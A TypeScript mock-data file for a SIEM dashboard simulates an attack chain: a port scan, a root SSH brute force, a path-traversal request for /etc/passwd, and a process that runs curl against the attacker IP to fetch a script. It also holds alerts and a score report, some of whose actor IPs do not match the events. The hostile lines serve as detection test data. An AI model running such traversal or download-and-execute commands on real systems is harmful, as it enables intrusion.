// Contract-shaped data (contracts/api.md) for developing without the backend:
// a port scan followed by an SSH brute force from the same attacker, which the
// detection correlates into one chain, plus a missed technique.
import type { Alert, RejectedLine, ScoreReport, SiemEvent } from "../types/api";

const T0 = 1760440000000;
const ATTACKER = "10.10.0.66";

function authFail(id: number, offsetMs: number): SiemEvent {
  return {
    id,
    timestamp_ms: T0 + offsetMs,
    source: "auth",
    type: "auth_fail",
    actor: ATTACKER,
    target: "cible-ssh",
    severity: "low",
    raw: `sshd[812]: Failed password for root from ${ATTACKER} port 4${id}210 ssh2`,
    details: { user: "root", service: "sshd" },
  };
}

export const MOCK_EVENTS: SiemEvent[] = [
  {
    id: 1,
    timestamp_ms: T0,
    source: "network",
    type: "port_scan",
    actor: ATTACKER,
    target: "cible-ssh",
    severity: "medium",
    raw: `SYN ${ATTACKER} -> 10.10.0.10 ports 1-1024`,
    details: { ports_probed: 1024 },
  },
  authFail(2, 4000),
  authFail(3, 5000),
  authFail(4, 6000),
  authFail(5, 7000),
  {
    id: 6,
    timestamp_ms: T0 + 9000,
    source: "auth",
    type: "auth_success",
    actor: ATTACKER,
    target: "cible-ssh",
    severity: "info",
    raw: `sshd[812]: Accepted password for root from ${ATTACKER} port 41210 ssh2`,
    details: { user: "root", service: "sshd" },
  },
  {
    id: 7,
    timestamp_ms: T0 + 15000,
    source: "web",
    type: "http_request",
    actor: ATTACKER,
    target: "cible-web",
    severity: "info",
    raw: `GET /admin/../../etc/passwd HTTP/1.1" 404`,
    details: { status: 404, path: "/admin/../../etc/passwd" },
  },
  {
    id: 8,
    timestamp_ms: T0 + 21000,
    source: "agent",
    type: "new_process",
    actor: "pid 4242",
    target: "cible-poste",
    severity: "low",
    raw: "exec /usr/bin/curl http://10.10.0.66/x.sh",
    details: { user: "www-data" },
  },
];

export const MOCK_ALERTS: Alert[] = [
  {
    id: 1,
    rule: "port_scan",
    mitre: "T1046",
    actor: "203.0.113.9",
    timestamp_ms: T0 + 2000,
    last_seen_ms: T0 + 2000,
    repeat_count: 1,
    severity: "medium",
    confidence: 0.7,
    event_ids: [1],
    chain_id: 1,
  },
  {
    id: 2,
    rule: "ssh_bruteforce",
    mitre: "T1110.001",
    actor: "203.0.113.9",
    timestamp_ms: T0 + 7500,
    last_seen_ms: T0 + 7500,
    repeat_count: 1,
    severity: "high",
    confidence: 0.9,
    event_ids: [2, 3, 4, 5],
    chain_id: 1,
  },
  {
    id: 3,
    rule: "suspicious_process",
    mitre: "",
    actor: "10.0.0.7",
    timestamp_ms: T0 + 22000,
    last_seen_ms: T0 + 22000,
    repeat_count: 1,
    severity: "low",
    confidence: 0.3,
    event_ids: [8],
    chain_id: null,
  },
];

export const MOCK_REJECTED: RejectedLine[] = [
  {
    id: 1,
    timestamp_ms: T0 + 3000,
    source: "auth",
    raw: "sshd[812]: Connection reset by authenticating user root 10.10.0.66 port 41210 [preauth]",
    reason: "unknown auth.log line",
  },
  {
    id: 2,
    timestamp_ms: T0 + 16000,
    source: "web",
    raw: '10.10.0.66 - - "\\x16\\x03\\x01\\x02\\x00\\x01" 400',
    reason: "malformed request line",
  },
];

export const MOCK_SCORE: ScoreReport = {
  true_positives: 2,
  false_negatives: 1,
  false_positives: 1,
  mean_detection_ms: 2750,
  by_technique: [
    { technique: "port_scan", detected: true, detection_ms: 2000 },
    { technique: "ssh_bruteforce", detected: true, detection_ms: 3500 },
    { technique: "dir_enum", detected: false, detection_ms: null },
  ],
};
